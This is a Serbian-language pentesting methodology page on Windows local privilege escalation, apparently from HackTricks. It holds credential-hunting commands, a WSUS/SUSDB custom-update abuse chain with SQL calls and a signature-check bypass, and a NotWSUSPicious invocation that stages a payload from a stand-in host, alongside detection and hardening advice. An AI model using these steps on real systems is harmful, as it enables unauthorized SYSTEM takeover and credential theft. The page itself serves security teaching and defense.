# <span class="translation-source-anchor" id="lokalno-podizanje-privilegija-u-windows-u"></span><span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Lokalna eskalacija privilegija u Windows-u

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="najbolji-alat-za-pronalaženje-vektora-za-lokalno-podizanje-privilegija-u-windows-u-winpeas"></span><span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Najbolji alat za pronalaženje vektora lokalne eskalacije privilegija u Windows-u:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Ova stranica objedinjuje opštu metodologiju za eskalaciju privilegija u Windows-u iz nekoliko temeljnih vodiča.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Praktičan tok enumeracije oslanja se i na radionice i kontrolne liste zajednice.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Materijal o ranijim napadima uključuje prezentaciju sa konferencije DerbyCon o eskalaciji privilegija u Windows-u.<sup>[[5]](#references)</sup>

Za sažet pregled koristite [kontrolnu listu za lokalnu eskalaciju privilegija](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="osnove-windows-a"></span><span class="translation-source-anchor" id="initial-windows-theory"></span>Osnovna teorija o Windows-u

### <span class="translation-source-anchor" id="tokeni-pristupa"></span><span class="translation-source-anchor" id="access-tokens"></span>Pristupni tokeni

**Ako ne znate šta su pristupni tokeni u Windows-u, pročitajte sledeću stranicu pre nego što nastavite:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL-ovi - DACL-ovi/SACL-ovi/ACE-ovi

**Za više informacija o ACL-ovima - DACL-ovima/SACL-ovima/ACE-ovima pogledajte sledeću stranicu:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Nivoi integriteta

**Ako ne znate šta su nivoi integriteta u Windows-u, pročitajte sledeću stranicu pre nego što nastavite:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-bezbednosne-kontrole"></span><span class="translation-source-anchor" id="windows-security-controls"></span>Bezbednosni mehanizmi Windows-a

U Windows-u postoje različiti mehanizmi koji bi mogli da vas **spreče da izvršite enumeraciju sistema** ili pokrenete izvršne datoteke, ili čak da **otkriju vaše aktivnosti**. Trebalo bi da **pročitate** sledeću **stranicu** i **izvršite enumeraciju** svih ovih **odbrambenih** **mehanizama** pre nego što započnete enumeraciju radi eskalacije privilegija:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Fizički pristup takođe može da pretvori izmenu UEFI NVRAM-a van pokrenutog sistema u DMA pristup pre pokretanja i lanac za izmenu Windows `SYSTEM` memorije:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="zaštita-administratora--tiho-podizanje-privilegija-uiaccess-a"></span><span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Zaštita administratora / tiho podizanje privilegija pomoću UIAccess-a

Procesi sa UIAccess-om pokrenuti preko `RAiLaunchAdminProcess` mogu se zloupotrebiti za dostizanje visokog nivoa integriteta bez upita kada se zaobiđu AppInfo provere bezbednih putanja. Pogledajte ovde namenski postupak za zaobilaženje zaštite administratora pomoću UIAccess-a:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Prosleđivanje podešavanja registra za funkcije pristupačnosti na bezbednoj radnoj površini može se zloupotrebiti za proizvoljan upis u registar sa privilegijama naloga SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Novije verzije Windows-a uvele su i putanju za lokalnu eskalaciju privilegija putem **SMB-a na proizvoljnom portu**, pri kojoj se privilegovana lokalna NTLM autentifikacija prosleđuje nazad preko ponovo upotrebljene SMB TCP veze:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informacije o sistemu

Za lokalni pregled iz postojeće PowerShell sesije pogledajte [Enumeraciju Windows-a pomoću .NET-a](../basic-powershell-for-pentesters/dotnet-enumeration.md). Ovi primeri dopunjuju provere u nastavku bez pokretanja zasebnih izvršnih datoteka za enumeraciju.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumeracija informacija o verziji

Proverite da li verzija Windows-a ima neku poznatu ranjivost (proverite i primenjene zakrpe).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="eksploiti-za-određene-verzije"></span><span class="translation-source-anchor" id="version-exploits"></span>Eksploatacije specifične za verziju

Ovaj [sajt](https://msrc.microsoft.com/update-guide/vulnerability) koristan je za pronalaženje detaljnih informacija o Microsoft bezbednosnim ranjivostima. Baza sadrži više od 4.700 bezbednosnih ranjivosti, što pokazuje **ogromnu površinu napada** koju predstavlja Windows okruženje.

**Na sistemu**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas ima ugrađen watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — popisuje verziju OS-a, instalirana ažuriranja i odabrane potencijalno relevantne bezbednosne izveštaje; proverite tačan proizvod i ažuriranja koja zamenjuju prethodna pre nego što rezultat smatrate primenljivim.

Za lokalni exploit specifičan za određenu verziju proverite **arhitekturu pokrenutog procesa**, kao i arhitekturu OS-a. Na 64-bitnom Windows-u, 32-bitni proces podleže [WOW64 preusmeravanju sistema datoteka](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` se obično razrešava u 32-bitni sistemski direktorijum, dok `%windir%\Sysnative` tom procesu omogućava pristup izvornom sistemskom direktorijumu. Taj alias nije dostupan 64-bitnom procesu. Verzija OS-a ili kandidat zasnovan na nedostajućem KB-u ne dokazuju da je iskorišćavanje moguće; uporedite pokrenutu verziju, instalirano ažuriranje ili ažuriranje koje ga zamenjuje, arhitekturu procesa i preduslove za exploit sa [Microsoft bezbednosnim biltenom](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) za konkretan problem.

Za primer oštećenja memorije servisa pogledajte [pomeraje prstenastog bafera deljene memorije za MIDI kojima upravlja klijent](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Objavljeni pomeraji steka važe samo za testiranu verziju; dostizanje `LOCAL SERVICE` razlikuje se od kasnijeg koraka [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) kojim se dolazi do `SYSTEM`.<sup>[[44]](#references)</sup>

**Lokalno, uz informacije o sistemu**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**GitHub repozitorijumi sa exploitima:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Okruženje

Da li su neki akreditivi ili korisne informacije sačuvani u promenljivama okruženja?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Istorija PowerShell-a

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Ako je [PowerShell profil](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) dostupan za pisanje, to je zasebna mogućnost za izvršavanje pri pokretanju; proverite da li korisnik s višim privilegijama zaista učitava taj profil pre nego što to smatrate eskalacijom privilegija.

### <span class="translation-source-anchor" id="powershell-transcript-datoteke"></span><span class="translation-source-anchor" id="powershell-transcript-files"></span>Datoteke PowerShell transkripata

Kako da uključite ovu funkciju možete saznati na [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` je samo primer. [Politika PowerShell transkripcije](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) obično upisuje datoteke u fasciklu Documents svakog korisnika, ali podešavanje `OutputDirectory` ili `Start-Transcript -OutputDirectory` može da preusmeri datoteke u deljenu ili skrivenu fasciklu. Proverite efektivnu putanju za izlazne datoteke i ACL datoteke pre nego što pregledate transkript: on može da sadrži argumente komandi i izlazne podatke, uključujući akreditive. Čitljiv transkript predstavlja trag samo ako njegov sadržaj otkriva upotrebljiv identitet s višim privilegijama i ako taj identitet može da se prijavi u odgovarajućem kontekstu.

### <span class="translation-source-anchor" id="evidentiranje-modula-u-powershell-u"></span><span class="translation-source-anchor" id="powershell-module-logging"></span>Evidentiranje PowerShell modula

Beleže se detalji izvršavanja PowerShell pipeline-a, uključujući izvršene komande, pozive komandi i delove skripti. Međutim, potpuni detalji izvršavanja i izlazni rezultati možda neće biti zabeleženi.

Da biste ovo omogućili, pratite uputstva u odeljku „Datoteke transkripta“ u dokumentaciji, birajući **„Module Logging“** umesto **„Powershell Transcription“**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Da biste videli poslednjih 15 događaja iz PowersShell logova, možete izvršiti:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **beleženje blokova skripte**

Beleži se potpuna evidencija aktivnosti i celokupnog sadržaja izvršavanja skripte, čime se obezbeđuje da svaki blok koda bude dokumentovan dok se izvršava. Ovaj proces čuva sveobuhvatan revizorski trag svake aktivnosti, koristan za forenzičku analizu i analizu zlonamernog ponašanja. Dokumentovanje svih aktivnosti u trenutku izvršavanja pruža detaljan uvid u proces.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Događaji evidentiranja za blok skripte nalaze se u Windows Event Viewer-u na putanji: **Dnevnici aplikacija i usluga > Microsoft > Windows > PowerShell > Operativni**.\
Da biste videli poslednjih 20 događaja, možete koristiti:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Internet podešavanja

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="diskovi"></span><span class="translation-source-anchor" id="drives"></span>Disk jedinice

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Ranije smernice su sažele rizik na sledeći način:

Možete kompromitovati sistem ako se ažuriranja ne zahtevaju preko http**S**, već preko http.

HTTP WSUS krajnja tačka predstavlja razlog za proveru mogućnosti presretanja metapodataka ažuriranja. Iskorišćavanje zavisi i od toga da li klijent koristi taj WSUS server, da li napadač može da presretne ili kontroliše njegov saobraćaj, kao i od klijentove politike poverenja u ažuriranja i njihove instalacije. Sam URL ne dokazuje mogućnost izvršavanja koda. [Microsoft preporučuje TLS za WSUS metapodatke](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Počnite tako što ćete proveriti da li mreža koristi WSUS ažuriranja bez SSL-a, pokretanjem sledećeg u cmd-u:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ili sledeće u PowerShell-u:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Ako dobijete odgovor poput nekog od ovih:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

A ako je `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` ili `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` jednako `1`.

Prvobitna tvrdnja o uslovima primenljivosti glasila je:

Tada **se ranjivost može iskoristiti.** Ako je poslednja vrednost u registru jednaka 0, WSUS unos će biti zanemaren.

Kada je `UseWUServer` jednako `1`, Windows Update koristi konfigurisanu intranet uslugu. To potvrđuje preduslov za presretanje HTTP saobraćaja, ali ne dokazuje da su presretanje, prihvatanje zlonamernog ažuriranja ili instalacija sa povišenim privilegijama mogući. Kada je vrednost `0`, ta politika ne bira ovu konkretnu konfigurisanu WSUS krajnju tačku.

Za iskorišćavanje ovih ranjivosti možete koristiti alate kao što su: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- To su skripte za MiTM napade koje ubacuju „lažna“ ažuriranja u WSUS saobraćaj bez SSL-a.

Pročitajte istraživanje ovde:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Pročitajte ceo izveštaj ovde**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
U osnovi, ovo je propust koji ta greška iskorišćava:

> Ako možemo da izmenimo podešavanja proksija za svog lokalnog korisnika, a Windows Updates koristi proksi konfigurisan u podešavanjima Internet Explorera, onda možemo da pokrenemo [PyWSUS](https://github.com/GoSecure/pywsus) lokalno, presretnemo sopstveni saobraćaj i izvršimo kod kao korisnik sa povišenim privilegijama na svom uređaju.
>
> Osim toga, pošto WSUS usluga koristi podešavanja trenutnog korisnika, koristiće i njegovo skladište sertifikata. Ako generišemo samopotpisani sertifikat za WSUS ime hosta i dodamo ga u skladište sertifikata trenutnog korisnika, moći ćemo da presretnemo i HTTP i HTTPS WSUS saobraćaj. WSUS ne koristi mehanizme nalik HSTS-u koji bi pri prvoj upotrebi proverili pouzdanost sertifikata. Ako korisnik smatra prikazani sertifikat pouzdanim i sertifikat ima odgovarajuće ime hosta, usluga će ga prihvatiti.

Ovu ranjivost možete iskoristiti pomoću alata [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (kada bude objavljen).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Ažuriranja pod kontrolom WSUS administratora

Postoji zaseban put kada trenutni identitet može da **objavljuje i odobrava** ažuriranja na WSUS serveru. Proverite efektivno članstvo u serverskoj grupi `WSUS Administrators` i sve delegirane WSUS dozvole, pa utvrdite koja bi grupa klijentskih računara primila odobreno ažuriranje. [Microsoft zahteva privilegije WSUS administratora za odobravanje ažuriranja](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), a [dokumentuje odnos poverenja pri objavljivanju](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): klijenti moraju da veruju sertifikatu za potpisivanje koji se koristi za lokalno objavljen sadržaj. Pre nego što ovo smatrate putem za eskalaciju privilegija, potvrdite da je predloženo ažuriranje potpisano i prihvaćeno, da je primenljivo na cilj i da se instalira u kontekstu sa višim privilegijama. Sama HTTP vrednost `WUServer` ili naziv grupe ne potvrđuju te uslove.

### <span class="translation-source-anchor" id="zloupotreba-prilagođenih-ažuriranja-susdb-nepotpisani-payload-i-preko-txtesd"></span><span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Zloupotreba prilagođenih ažuriranja u SUSDB-u: nepotpisani sadržaj preko `.txt`/`.esd`

Ovo je drugačije narušavanje granice poverenja od presretanja HTTP WSUS veze: preduslov je dovoljan nivo pristupa **uskladištenim procedurama WSUS baze podataka (`SUSDB`)** za objavljivanje i odobravanje prilagođenog ažuriranja. Jedan praktičan način ulaska jeste prosleđivanje autentifikacije računara uzvodnog WSUS servera zasebnom MSSQL serveru na kojem se nalazi `SUSDB`; tačan preduslov zavisi od konkretne implementacije, zato prvo popišite dozvole za `EXECUTE` umesto da pretpostavite administratorska prava nad SQL-om.<sup>[[38]](#references)[[39]](#references)</sup>

Za zaseban put napada koji prosleđuje autentifikaciju WSUS klijenta sa HTTP/8530 na LDAP, SMB ili AD CS, pogledajte [Zloupotreba WSUS HTTP-a za NTLM relay](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="provera-relay-a-ka-eksternoj-bazi-podataka-i-dozvola-za-procedure"></span><span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Potvrdite prosleđivanje autentifikacije ka spoljnoj bazi podataka i prava nad procedurama

U okruženjima u kojima WSUS koristi spoljni SQL Server, prvo proverite da li nalog WSUS servera može da se autentifikuje na bazu podataka i da li NTLM relay može da dosegne servis na odredišnoj adresi. Serverska SQL uloga može da omogući pristup procedurama za objavljivanje ažuriranja čak i kada su direktni upisi u tabele zabranjeni; neuspešan `UPDATE` nad `SUSDB` ne dokazuje da je objavljivanje blokirano. Pre pokušaja objavljivanja prilagođenog ažuriranja, u ovlašćenoj SQL sesiji proverite efektivni identitet, članstvo u ulogama i dozvole nad procedurama.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Aktuelne definicije procedura i instalirani `SoftwareDistributionPackage.xsd` korisni su pri rekonstrukciji validnih metapodataka ažuriranja. Nadređeni paket i podređeni sadržaj zahtevaju po `UpdateIdentity` (tip fragmenta `1`), `LocalizedProperties` (`4`) i `ExtendedProperties` (`2`); zabeležite ID lokalne revizije koji vrati svaki poziv `spImportUpdate` i obezbedite da odnos između paketa i podređenog sadržaja, sažeci, veličina, URL sadržaja i revizija budu međusobno usklađeni. Ovo je postupak objavljivanja koji menja stanje, pa jedan uspešan poziv uskladištene procedure nije dokaz da je došlo do izvršavanja na klijentskoj strani.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="napravite-ciljajte-i-odobrite-ažuriranje"></span><span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Napravite ažuriranje, odredite cilj i odobrite ga

Postupak za prilagođena ažuriranja koristi legitimne WSUS procedure kao ograničeni API za objavljivanje. Važni prelazi stanja su:<sup>[[38]](#references)</sup>

| Faza | Relevantne uskladištene procedure |
| --- | --- |
| Uvoz metapodataka ažuriranja | `spImportUpdate` |
| Čuvanje preduslova, lokalizovanih i proširenih XML fragmenata | `spSaveXMLFragment` |
| Povezivanje sažetka sadržaja sa URL-om koji kontroliše napadač | `spSetBatchURL` |
| Listanje ili pravljenje grupe računara i dodavanje klijenta | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Odobravanje instalacije za tu grupu | `spDeployUpdate` uz `@actionID = 0` i `@isAssigned = 1` |

Naziv datoteke, sažeci, veličina i obrađivač `CommandLineInstallation` moraju biti usklađeni u svim uvezenim metapodacima i fragmentima. Nakon dodeljivanja URL-a sadržaja i ciljne grupe, završno odobrenje izgleda otprilike ovako; koristite nove identifikatore ažuriranja, grupe i raspoređivanja umesto ponovne upotrebe GUID-ova iz primera.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Zaobilaženje provere potpisa na osnovu ekstenzije

WSUS obično odbacuje proizvoljan nepotpisan izvršni sadržaj. Međutim, u `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, .NET putanja `VerifyFile` postavlja svoju zastavicu za proveru sertifikata na false kada se zadati naziv datoteke završava sa `.txt` ili `.esd`; provera `CheckCertificateSignature` se zatim preskače bez prethodnog utvrđivanja da li su ti bajtovi tekst ili legitimna ESD slika. Zato neizmenjena PE datoteka nazvana, na primer, `payload.exe.txt` može proći proveru sadržaja i kasnije biti pokrenuta putem obrađivača za instalaciju ažuriranja iz komandne linije. Ovo je greška u primeni pravila i prepoznavanju tipa sadržaja, a ne falsifikovanje potpisa.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-kompatibilno-postavljanje-i-automatizacija"></span><span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Priprema sadržaja kompatibilna sa BITS-om i automatizacija

Pozivanje `spDeployUpdate` navodi WSUS da preuzme registrovani sadržaj. Izvor mora da ispuni BITS-ove zahteve za HTTP: sama dostupnost URL-a nije dovoljna, jer prenos koristi početni tok `HEAD`/`GET` i zahteve za opsege bajtova. Server bez podrške za Range dovodi do WSUS greške pri sinhronizaciji `EventId=364`, koja navodi da BITS zahteva zaglavlje protokola Range.<sup>[[39]](#references)</sup>

Istraživački PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) generiše SQL potreban za lanac uvoza, fragmentacije, URL-a, grupe i postavljanja, uključuje modifikovani MSSQL klijent za njegovo izvršavanje i sadrži `BitsWebServer.py` za pripremu sadržaja. Minimalni primer pokretanja u ovlašćenom laboratorijskom okruženju je:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="neinteraktivno-izvršavanje-i-postojanost-pri-ponovnim-pokušajima"></span><span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Izvršavanje bez intervencije korisnika i postojanost putem ponovnih pokušaja

Interakcija na strani klijenta zavisi od politike. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, opcija `4 - Auto download and schedule install`, omogućava da se odobreno ažuriranje preuzme i instalira prema podešenom rasporedu, bez potrebe da ga korisnik ručno izabere. Tokom testiranja, payload čije je ažuriranje ostalo neuspešno ili nedovršeno odmah je ponovo ponuđen nakon što se callback proces završio, pa ponašanje pri ponovnom pokušaju može postati mehanizam postojanosti kroz ponavljano izvršavanje; to je upadljivo jer klijent prikazuje stanje neuspelog ažuriranja.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="pravci-za-detekciju-i-ojačavanje-zaštite"></span><span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Polazne tačke za detekciju i ojačavanje zaštite

Korisne polazne tačke na strani servera i klijenta za ovaj lanac su:<sup>[[39]](#references)</sup>

- Proverite izvršavanje `SUSDB` nad `spCreateTargetGroup`, `spSetBatchURL` i `spDeployUpdate`; istražite nove grupe za ciljanje, spoljne izvore sadržaja, payload-e ažuriranja `.txt`/`.esd` i postavljanja koja su izvršili neočekivani identiteti (naročito nalozi koji nisu računarski).
- Pregledajte `C:\Program Files\Update Services\LogFiles` u potrazi za `ContentSyncAgent`, `FileVerified`, pogrešno napisanim `FileVerficationFailed` i `EventId=364`; pri proveri uzmite u obzir ekstenziju payload-a i prepoznatljivi sadržaj datoteke, umesto da verujete samo sufiksu.
- Tražite instalacije Windows Update-a koje uzastopno ne uspevaju i ponovo se pokušavaju, kao i izvršavanje PE datoteka ili neočekivanu aktivnost podređenih procesa ili mrežnu aktivnost povezanu sa sadržajem koji nosi nazive `.txt` ili `.esd`.
- Zahtevajte Extended Protection for Authentication na servisu baze podataka tamo gde je podržan i ograničite mrežni pristup bazi podataka na WSUS server i ovlašćene administrativne sisteme. Svedite prava `EXECUTE` nad procedurama za prilagođena ažuriranja na najmanju potrebnu meru i proveravajte njihovu upotrebu.

## <span class="translation-source-anchor" id="alati-za-automatsko-ažuriranje-trećih-strana-i-agent-ipc-lokalni-privesc"></span><span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Automatski programi za ažuriranje trećih strana i IPC agenata (lokalna eskalacija privilegija)

Mnogi poslovni agenti izlažu IPC interfejs na localhost-u i privilegovani kanal za ažuriranje. Ako se agent može navesti da se registruje na server napadača, a program za ažuriranje veruje neovlašćenom korenskom CA sertifikatu ili se oslanja na slabe provere potpisnika, lokalni korisnik može da isporuči zlonamerni MSI koji će SYSTEM servis instalirati. Ovde pogledajte uopštenu tehniku (zasnovanu na lancu Netskope stAgentSvc – CVE-2025-0309):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM preko TCP 9401)

Prvobitni opis vezan za verziju i napomena za izviđanje glasili su:

Veeam B&R < `11.0.1.1261` izlaže servis na localhost-u, na portu **TCP/9401**, koji obrađuje poruke pod kontrolom napadača, što omogućava izvršavanje proizvoljnih komandi kao **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Izviđanje**: potvrdite servis koji sluša i verziju, npr. pomoću `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication i Cloud Connect koriste osnovni servis za pravljenje rezervnih kopija na portu **TCP/9401 podrazumevano**. [Veeamovo bezbednosno obaveštenje](https://www.veeam.com/kb4424) opisuje neautentifikovano otkrivanje šifrovanih akreditiva konfiguracione baze podataka unutar mrežnog perimetra za pravljenje rezervnih kopija; zaseban javni PoC demonstrira putanju za izvršavanje komandi kao **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Servis može biti vezan i za adrese van localhost-a, zato proverite njegovu stvarnu adresu i PID.

- **Izviđanje**: potvrdite da TCP/9401 pripada `Veeam.Backup.Service.exe`, a zatim pregledajte instalirani proizvod i metapodatke o zakrpama. `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` su naznake, a ne potpuna provera zakrpljenosti.
